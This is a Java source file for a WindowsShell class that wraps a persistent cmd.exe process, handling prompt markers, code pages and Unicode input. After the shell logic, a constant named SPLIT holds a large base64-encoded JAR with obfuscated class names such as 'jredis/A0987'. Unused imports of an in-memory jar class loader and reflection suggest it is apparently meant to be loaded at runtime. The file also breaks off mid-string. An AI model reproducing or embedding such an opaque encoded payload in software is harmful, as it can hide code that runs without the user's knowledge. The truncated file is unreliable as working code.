package com.codejune.shell;

import com.codejune.Shell;
import com.codejune.core.BaseException;
import com.codejune.core.Closeable;
import com.codejune.core.Encoding;
import com.codejune.core.classinfo.MemoryJarClassLoader;
import com.codejune.core.util.Base64Util;
import com.codejune.core.util.StringUtil;
import java.io.*;
import java.lang.reflect.Method;
import java.nio.charset.Charset;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.UUID;
import java.util.regex.Pattern;

/**
 * LocalShell
 *
 * @author ZJ
 */
public final class WindowsShell extends Shell {

    private final String intDirectory;

    private Process process;

    private BufferedReader inputStreamReader;

    private BufferedWriter bufferedWriter;

    private final String promptId = UUID.randomUUID().toString();

    private final String promptMarker = "\033" + this.promptId;

    private final String inputFileVariable = "__CJ_INPUT_" + this.promptId;

    private final Path inputFile = Path.of(System.getProperty("java.io.tmpdir"), this.inputFileVariable + ".cmd");

    private Charset consoleCharset;

    private static final String NEW_LINE = "\r\n";

    private static final String CONTINUATION_PROMPT = "More? ";

    private static final Pattern CODE_PAGE = Pattern.compile("[0-9]+\\s*$");

    private static final Pattern NON_ASCII = Pattern.compile("[^\\x00-\\x7f]+");

    public WindowsShell(String intDirectory) {
        this.intDirectory = intDirectory;
    }

    public WindowsShell() {
        this(null);
    }

    @Override
    public void init() {
        if (this.process != null) {
            return;
        }
        ProcessBuilder processBuilder = new ProcessBuilder("cmd.exe", "/D");
        String prompt = processBuilder.environment().getOrDefault("PROMPT", "$P$G");
        processBuilder.environment().put("PROMPT", "$E" + this.promptId + prompt + "$E" + this.promptId);
        processBuilder.environment().put(this.inputFileVariable, this.inputFile.toString());
        processBuilder.redirectErrorStream(true);
        if (!StringUtil.isEmpty(this.intDirectory)) {
            processBuilder.directory(new File(this.intDirectory));
        }
        try {
            this.consoleCharset = this.readConsoleCharset();
            this.process = processBuilder.start();
            this.inputStreamReader = new BufferedReader(new InputStreamReader(this.process.getInputStream(), this.consoleCharset));
            this.bufferedWriter = new BufferedWriter(new OutputStreamWriter(this.process.getOutputStream(), this.consoleCharset));
            this.readThroughPromptMarker(true);
            this.readThroughPromptMarker(true);
        } catch (IOException e) {
            throw new BaseException(e);
        }
    }

    @Override
    public synchronized String command(String command) {
        if (command == null) {
            return null;
        }
        this.init();
        String[] lines = command.split("\\r\\n|\\r|\\n", -1);
        StringBuilder result = new StringBuilder();
        try {
            CommandInput input = this.prepareInput(lines);
            boolean showPrompt = input.clearVariables().isEmpty();
            int nextLine = 0;
            while (nextLine < lines.length && this.process.isAlive()) {
                String firstLine = lines[nextLine];
                String wireLine = input.lines()[nextLine++];
                String id = UUID.randomUUID().toString();
                String start = "__CMD_START_" + id + "__";
                String end = "__CMD_END_" + id + "__";
                String body = firstLine.isBlank() || firstLine.stripLeading().startsWith(":") ? "rem" : wireLine;
                String prefix = "for %# in (start run end) do @if %#==start (echo(" + start
                        + ") else if %#==end (echo(" + end + ") else ";
                this.writeLine(prefix + body);
                this.awaitEcho(prefix, firstLine, showPrompt);
                showPrompt = true;
                String startLine = start + NEW_LINE;
                boolean promptAlreadyRead = false;
                String chunk;
                while ((chunk = this.readChunk(true)) != null && !chunk.equals(startLine)) {
                    if (this.isPrompt(chunk)) {
                        this.publish(chunk);
                        this.readThroughPromptMarker(true);
                        promptAlreadyRead = true;
                        break;
                    }
                    if (chunk.equals(CONTINUATION_PROMPT)) {
                        this.publish(chunk);
                        String continuation = null;
                        if (nextLine < lines.length) {
                            continuation = lines[nextLine];
                            this.writeLine(input.lines()[nextLine++]);
                        }
                        String echo = this.readChunk(false);
                        if (echo != null) {
                            this.publish(continuation == null ? echo : continuation + NEW_LINE);
                        }
                    } else {
                        this.append(result, chunk);
                    }
                }
                String clearVariables = nextLine == lines.length ? input.clearVariables() : "";
                if (startLine.equals(chunk) && this.readCommandOutput(result, end + NEW_LINE, true)) {
                    this.finishCommand(id, clearVariables, false);
                } else if (promptAlreadyRead && !clearVariables.isEmpty()) {
                    this.finishCommand(id, clearVariables, true);
                }
            }
            return result.toString().replace(NEW_LINE, "\n");
        } catch (IOException e) {
            throw new BaseException(e);
        }
    }

    @Override
    public void close() {
        Closeable.closeNoError(this.inputStreamReader);
        Closeable.closeNoError(this.bufferedWriter);
        if (this.process != null) {
            this.process.destroy();
        }
    }

    /**
     * 异步执行
     *
     * @param command command
     * */
    public void asyncCommand(String command) {
        this.init();
        try {
            this.writeLine(command);
        } catch (IOException e) {
            throw new BaseException(e);
        }
    }

    private Charset readConsoleCharset() throws IOException {
        Process codePageProcess = new ProcessBuilder("cmd.exe", "/D", "/C", "chcp")
                .redirectErrorStream(true)
                .start();
        try (InputStream output = codePageProcess.getInputStream()) {
            String response = new String(output.readAllBytes(), StandardCharsets.US_ASCII);
            var codePage = CODE_PAGE.matcher(response);
            if (codePage.find()) {
                String number = codePage.group().strip();
                if (number.equals("65001")) {
                    return StandardCharsets.UTF_8;
                }
                if (Charset.isSupported("cp" + number)) {
                    return Charset.forName("cp" + number);
                }
                if (Charset.isSupported("windows-" + number)) {
                    return Charset.forName("windows-" + number);
                }
            }
            return Encoding.NATIVE;
        } finally {
            codePageProcess.destroy();
        }
    }

    private CommandInput prepareInput(String[] lines) throws IOException {
        String[] wireLines = lines.clone();
        StringBuilder assignments = new StringBuilder();
        StringBuilder clearVariables = new StringBuilder();
        int variableIndex = 0;
        String variablePrefix = "__CJ_" + this.promptId.substring(0, 8) + "_";
        for (int i = 0; i < lines.length; i++) {
            var matcher = NON_ASCII.matcher(lines[i]);
            if (!matcher.find()) {
                continue;
            }
            StringBuilder wireLine = new StringBuilder();
            do {
                String variable = variablePrefix + variableIndex++;
                assignments.append("@set \"").append(variable).append('=').append(matcher.group()).append('"').append(NEW_LINE);
                clearVariables.append("@set \"").append(variable).append("=\" & ");
                matcher.appendReplacement(wireLine, "%" + variable + "%");
            } while (matcher.find());
            matcher.appendTail(wireLine);
            wireLines[i] = wireLine.toString();
        }
        if (!assignments.isEmpty()) {
            this.loadInputFragments(assignments.toString());
        }
        return new CommandInput(wireLines, clearVariables.toString());
    }

    private void loadInputFragments(String assignments) throws IOException {
        String marker = "__CMD_INPUT_" + UUID.randomUUID() + "__";
        String loader = "\"%" + this.inputFileVariable + "%\" & @echo(" + marker;
        Files.createFile(this.inputFile);
        try {
            Files.writeString(this.inputFile, assignments, this.consoleCharset);
            this.writeLine(loader);
            this.awaitEcho(loader, null, true);
            StringBuilder output = new StringBuilder();
            if (!this.readCommandOutput(output, marker + NEW_LINE, false) || !output.isEmpty()) {
                throw new IOException("Could not load Unicode cmd input: " + output);
            }
        } finally {
            Files.deleteIfExists(this.inputFile);
        }
    }

    private record CommandInput(String[] lines, String clearVariables) {}

    private boolean readCommandOutput(StringBuilder result, String end, boolean publish) throws IOException {
        String chunk;
        while ((chunk = this.readChunk(false)) != null) {
            boolean atEnd = chunk.endsWith(end);
            String output = atEnd ? chunk.substring(0, chunk.length() - end.length()) : chunk;
            result.append(output.replace(this.promptMarker, ""));
            if (publish) {
                this.publish(output);
            }
            if (atEnd) {
                return true;
            }
        }
        return false;
    }

    private void finishCommand(String id, String clearVariables, boolean promptAlreadyRead) throws IOException {
        String probe = clearVariables + "@rem " + id;
        this.writeLine(probe);
        boolean promptEnded = this.awaitEcho(probe, null, true);
        if (promptEnded || promptAlreadyRead) {
            this.readThroughPromptMarker(false);
            this.readThroughPromptMarker(false);
        }
    }

    private static final String SPLIT = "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